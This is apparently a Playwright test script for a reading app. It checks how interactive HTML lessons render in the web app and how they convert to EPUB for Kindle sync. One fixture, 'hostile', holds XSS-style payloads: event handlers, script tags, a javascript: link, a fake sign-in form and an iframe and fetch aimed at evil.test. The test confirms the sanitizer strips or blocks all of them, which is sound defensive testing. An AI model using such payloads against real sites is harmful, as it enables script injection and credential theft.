// Interactive lessons in the built web app, and the e-reader file the real sync service makes from the same upload.
// Usage: node scripts/test-web-lesson.mjs [screenshot folder] [folder of lessons to open too]   (build web/ first)
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import {createHash} from 'node:crypto';
import {chromium} from 'playwright-core';
import {preview} from 'vite';
import {createApp} from '../sync-server/server.mjs';
import {MemoryStore} from '../sync-server/store.mjs';
import {MemoryFiles} from '../sync-server/files.mjs';
import {exchange,deviceDownload} from '../sync-server/kindle.mjs';
import {lessonToEpub} from '../sync-server/lesson-epub.mjs';
const [shots,more]=process.argv.slice(2);
if(shots)fs.mkdirSync(shots,{recursive:true});
const web=await preview({root:'web',preview:{host:'127.0.0.1',port:0}});
const url='http://127.0.0.1:'+web.httpServer.address().port;
const store=new MemoryStore(),files=new MemoryFiles();
const api=http.createServer(createApp({store,files,verifyToken:async t=>t.slice(4)}));
await new Promise(r=>api.listen(0,'127.0.0.1',r));
const apiUrl=files.base='http://127.0.0.1:'+api.address().port;
const browser=await chromium.launch(process.env.CHROME_PATH?{executablePath:process.env.CHROME_PATH}:{channel:'msedge'});
const sample=fs.readFileSync('docs/sample-lesson.html','utf8');
const hostile=`<title>Hostile</title><h1 id="library-grid" class="modal toast" style="position:fixed">Hostile</h1>
<p onclick="window.pwned=1">text<img src=x onerror="window.pwned=1"><script>window.pwned=1</script></p>
<form action="https://evil.test"><input name=password><button>Sign in</button></form><iframe src="https://evil.test"></iframe>
<a id="bad" href="javascript:window.pwned=1">link</a><p>\\(\\href{javascript:alert(1)}{x}\\) \\(\\undefinedthing\\)</p>
<figure class="live"><p>still one</p><script>
const say=t=>{const p=document.createElement('p');p.className='got';p.textContent=t;root.append(p)};
try{say('parent '+parent.document.title)}catch(e){say('parent refused')}
try{say('storage '+localStorage.length)}catch(e){say('storage refused')}
fetch('https://evil.test/?x').then(()=>say('fetch worked'),()=>say('fetch refused'));
</script></figure>
<figure class="live"><p>still two</p><script>throw Error('broken')</script></figure>
<figure class="live"><p>still three</p><script>location='data:text/html,elsewhere'</script></figure>`;

// Pictures are taken at 1x: at an emulated 2x the browser draws only part of a sandboxed frame.
async function check(mobile){
  const uid=mobile?'phone':'desktop',errors=[],outside=[];
  const ctx=await browser.newContext({isMobile:mobile,hasTouch:mobile,serviceWorkers:'block',deviceScaleFactor:1,viewport:mobile?{width:390,height:844}:{width:1280,height:900}});
  ctx.setDefaultTimeout(15000);
  await ctx.route('**/*',async route=>{
    const req=route.request(),target=new URL(req.url());
    if(target.origin===url||target.origin===apiUrl||target.protocol==='blob:'||target.protocol==='data:')return route.continue();
    if(target.hostname==='evil.test')outside.push(req.url());
    const headers={'Access-Control-Allow-Origin':url,'Access-Control-Allow-Headers':'Content-Type, Authorization','Access-Control-Allow-Methods':'*'};
    if(req.method()==='OPTIONS')return route.fulfill({headers,status:204});
    if(!target.pathname.startsWith('/v1/'))return route.abort();
    const res=await fetch(apiUrl+target.pathname+target.search,{method:req.method(),headers:{authorization:req.headers().authorization||'','content-type':'application/json'},body:req.postData()||undefined});
    return route.fulfill({headers,status:res.status,contentType:'application/json',body:await res.text()});
  });
  // On a real network the maths fonts arrive after the lesson is drawn.
  await ctx.route(/KaTeX_.*\.woff2/,async route=>{await new Promise(r=>setTimeout(r,mobile?700:0));await route.fallback();});
  const page=await ctx.newPage();
  page.on('pageerror',e=>errors.push(String(e)));
  await page.goto(url,{waitUntil:'domcontentloaded'});
  await page.evaluate(uid=>{localStorage['read.sync.auth']=JSON.stringify({uid,email:uid+'@example.test',idToken:'dev:'+uid,refreshToken:'r',expiresAt:Date.now()+3600000});},uid);
  await page.reload({waitUntil:'domcontentloaded'});
  const add=async(name,html)=>{
    if(await page.evaluate(()=>document.documentElement.dataset.screen==='reader'))await page.evaluate(()=>document.querySelector('#back-btn, .back-btn, [title^="Back"]').click());
    const chooser=page.waitForEvent('filechooser');
    await page.evaluate(()=>document.querySelector('#import-btn').click());
    await (await chooser).setFiles({name,mimeType:'text/html',buffer:Buffer.from(html)});
    await page.locator('.lesson h1').first().waitFor();
  };
  const until=async(what,fn)=>{for(let n=0;n<80;n++){if(await fn())return;await page.waitForTimeout(250);}throw Error('Timed out: '+what);};
  const lesson=page.locator('.lesson');
  const wide=()=>lesson.evaluate(b=>b.scrollWidth<=b.clientWidth+1?[]:[...b.querySelectorAll('*')].filter(n=>n.getBoundingClientRect().right>b.getBoundingClientRect().left+b.clientWidth+1).slice(0,5).map(n=>n.outerHTML.slice(0,120)).concat(b.scrollWidth+' in '+b.clientWidth));
  const fits=async()=>assert.deepEqual(await wide(),[],'no sideways scrolling');

  await add('sample.html',sample);
  assert.equal(await lesson.locator('.lesson-math').count(),18);
  assert.equal(await lesson.locator('.lesson-math').first().textContent(),'theta');
  assert.ok((await lesson.locator('.lesson-math.display').boundingBox()).height>30,'the equation is drawn');
  assert.ok((await lesson.innerText()).includes('$5 or $6'));
  await page.evaluate(()=>document.fonts.load('16px KaTeX_Main'));
  // The live figure works, with the still one out of the way.
  const live=page.frameLocator('.lesson-frame');
  await live.getByText('The cosine is 0.71').waitFor();
  await live.locator('input').fill('0');
  await live.getByText('The cosine is 1.00').waitFor();
  assert.equal(await lesson.locator('figure > svg').isVisible(),false);
  // Steps, one at a time.
  const steps=lesson.locator('.steps > li:visible');
  assert.equal(await steps.count(),1);
  await lesson.getByRole('button',{name:'Next step'}).click();
  assert.equal(await steps.count(),2);
  await lesson.getByRole('button',{name:'Show all'}).click();
  assert.equal(await steps.count(),3);
  // Choices and an answer.
  const why=lesson.locator('.lesson-why');
  assert.equal(await why.first().isVisible(),false);
  await lesson.locator('.choices > li').first().click();
  assert.match(await why.first().innerText(),/Not this one/);
  await lesson.locator('.choices > li').nth(1).click();
  assert.equal(await lesson.locator('.choices > li.right').count(),1);
  const answer=lesson.locator('details p');
  assert.equal(await answer.isVisible(),false);
  await lesson.locator('summary').click();
  assert.equal(await answer.isVisible(),true);
  await fits();
  if(mobile){   // the text gets the width of the screen, and a long equation is made to fit it
    const text=await lesson.locator('p').first().evaluate(p=>p.clientWidth);
    assert.ok(text>=340,'text column on a phone: '+text);
  }
  if(shots)await page.screenshot({path:`${shots}/sample-${uid}.png`});
  await lesson.getByRole('link',{name:'the rule'}).click();
  assert.equal(new URL(page.url()).hash,'','a link inside the lesson stays inside it');

  // The same file reaches the Kindle as an EPUB.
  await page.evaluate(()=>window.dispatchEvent(new Event('online')));
  let row;
  await until('the lesson to upload',async()=>{
    const d=await exchange(store,files,uid,{action:'category',category:'none'},'full');
    row=d.books?.[0];return row&&await files.exists(uid,row.id)||row&&(await files.names(uid)).size>0;
  });
  assert.equal(row.format,'html');
  assert.equal(row.extension,'epub');
  const got=await deviceDownload(store,files,uid,{id:row.id},'full');
  assert.equal(got.status,200);
  assert.match(got.filename,/\.epub$/);
  assert.equal(got.body.subarray(0,2).toString(),'PK');

  // The Book layout, where opening an answer makes new pages.
  await page.evaluate(()=>{const s=JSON.parse(localStorage['read.settings']||'{}');s.textLayout='book';localStorage['read.settings']=JSON.stringify(s);});
  await page.reload({waitUntil:'domcontentloaded'});
  await page.locator('#library-grid .book-card').first().click();
  await lesson.waitFor();
  assert.equal(await lesson.locator('.lesson-math').count(),18,'opens again from the stored copy');
  await page.waitForTimeout(shots?2500:800);
  const width=()=>lesson.evaluate(b=>b.scrollWidth);
  if(shots)await page.screenshot({path:`${shots}/book-${uid}.png`});
  const before=await width();
  await lesson.evaluate(b=>{b.querySelectorAll('.lesson-btn')[1].click();b.querySelector('summary').click();});
  await page.waitForTimeout(500);
  assert.ok(await width()>=before);
  assert.equal(await width()%await lesson.evaluate(b=>b.clientWidth)<2||bookEdge(await width(),await lesson.evaluate(b=>b.clientWidth)),true,'whole pages');
  await page.evaluate(()=>{const s=JSON.parse(localStorage['read.settings']);s.textLayout='scroll';localStorage['read.settings']=JSON.stringify(s);});
  await page.reload({waitUntil:'domcontentloaded'});
  await page.locator('#library-grid .book-card').first().waitFor();

  // A lesson that tries things.
  await add('hostile.html',hostile);
  const frame=page.frameLocator('.lesson-frame').first();
  await frame.getByText('fetch refused').waitFor();
  assert.deepEqual(await frame.locator('.got').allTextContents(),['parent refused','storage refused','fetch refused']);
  await until('broken figures to fall back',async()=>(await Promise.all(['still two','still three'].map(t=>lesson.getByText(t).isVisible()))).every(Boolean));
  assert.equal(await lesson.locator('.lesson-frame').count(),1);
  assert.deepEqual(await lesson.evaluate(b=>({pwned:window.pwned,form:b.querySelectorAll('form,input,button,script,iframe[src]').length,
    h1:[b.querySelector('h1').id,b.querySelector('h1').className,b.querySelector('h1').getAttribute('style')],handlers:b.querySelectorAll('[onclick],[onerror]').length,
    links:[...b.querySelectorAll('a')].map(a=>a.getAttribute('href')),grids:document.querySelectorAll('#library-grid').length})),
    {pwned:undefined,form:0,h1:['heading-0','',null],handlers:0,links:[null],grids:1});
  assert.deepEqual(outside,[]);

  if(more)for(const name of mobile?['L001_vector-spaces.html']:fs.readdirSync(more).filter(f=>f.endsWith('.html'))){
    const html=fs.readFileSync(more+'/'+name,'utf8');
    await add(name,html);
    const n=await lesson.evaluate(b=>({math:b.querySelectorAll('.lesson-math').length,left:/\\\(|\\\[/.test(b.textContent),answers:b.querySelectorAll('details').length,wide:b.scrollWidth-b.clientWidth}));
    assert.ok(n.math>20&&!n.left&&n.answers>4&&n.wide<=1,name+' '+JSON.stringify(n));
    if(shots&&/^L0(01|11)/.test(name)){
      await page.waitForTimeout(500);
      await page.screenshot({path:`${shots}/${name.slice(0,4)}-top-${uid}.png`});
      await lesson.locator('figure').first().scrollIntoViewIfNeeded();
      await page.waitForTimeout(300);
      await page.screenshot({path:`${shots}/${name.slice(0,4)}-figure-${uid}.png`});
      await lesson.evaluate(b=>b.querySelectorAll('details').forEach(d=>{d.open=true;}));
      await page.waitForTimeout(500);
      // Only an equation marked as too long to fit may be cut off, and then it slides.
      assert.deepEqual(await lesson.evaluate(b=>[...b.querySelectorAll('.lesson-math.display:not(.long)')].filter(e=>e.scrollWidth>e.clientWidth+1).map(e=>e.textContent)),[]);
      await lesson.evaluate(b=>b.querySelectorAll('details').forEach(d=>{d.open=false;}));
      const last=lesson.locator('ol details').first();
      await last.locator('summary').click();
      await last.evaluate(d=>d.scrollIntoView({block:'center'}));
      await page.waitForTimeout(300);
      await page.screenshot({path:`${shots}/${name.slice(0,4)}-check-${uid}.png`});
    }
  }
  assert.deepEqual(errors.filter(e=>e!=='Error: broken'),[]);
  await ctx.close();
}
const bookEdge=(total,page)=>Math.min(total%page,page-total%page)<=2;

try{
  await Promise.all([check(false),check(true)]);
  // Every page of the e-reader files is well-formed XHTML.
  const page=await browser.newPage();
  const {unzipSync,strFromU8}=await import('../sync-server/node_modules/fflate/esm/index.mjs');
  const all=[['sample',sample],['hostile',hostile],...(more?fs.readdirSync(more).filter(f=>f.endsWith('.html')).map(f=>[f,fs.readFileSync(more+'/'+f,'utf8')]):[])];
  for(const [name,html] of all){
    const parts=unzipSync(await lessonToEpub({id:'x',html,fetchImage:async()=>null}));
    for(const [path,bytes] of Object.entries(parts))if(/\.(xhtml|opf|ncx|svg|xml)$/.test(path)){
      const bad=await page.evaluate(t=>new DOMParser().parseFromString(t,'application/xml').querySelector('parsererror')?.textContent,strFromU8(bytes));
      assert.equal(bad,undefined,name+' '+path);
    }
    if(shots&&/^(sample|L001)/.test(name)){
      await page.setViewportSize({width:536,height:724});
      const css=strFromU8(parts['OEBPS/style.css']);
      let t=strFromU8(parts['OEBPS/text.xhtml']).replace(/<link[^>]*>/,'<style>'+css.replace(/&/g,'')+'</style>');
      for(const [path,bytes] of Object.entries(parts))if(/images\//.test(path))t=t.replaceAll('src="'+path.slice(6)+'"','src="data:'+(path.endsWith('svg')?'image/svg+xml':'image/png')+';base64,'+Buffer.from(bytes).toString('base64')+'"');
      fs.writeFileSync(shots+'/kindle.xhtml',t);
      await page.goto('file:///'+fs.realpathSync(shots+'/kindle.xhtml').replaceAll('\\','/'));
      await page.screenshot({path:`${shots}/kindle-${name.slice(0,6)}.png`,fullPage:true});
      await page.goto('about:blank');
    }
  }
  console.log('Lessons: OK ('+all.length+' files)');
}finally{await browser.close();await web.close();api.close();api.closeAllConnections?.();}
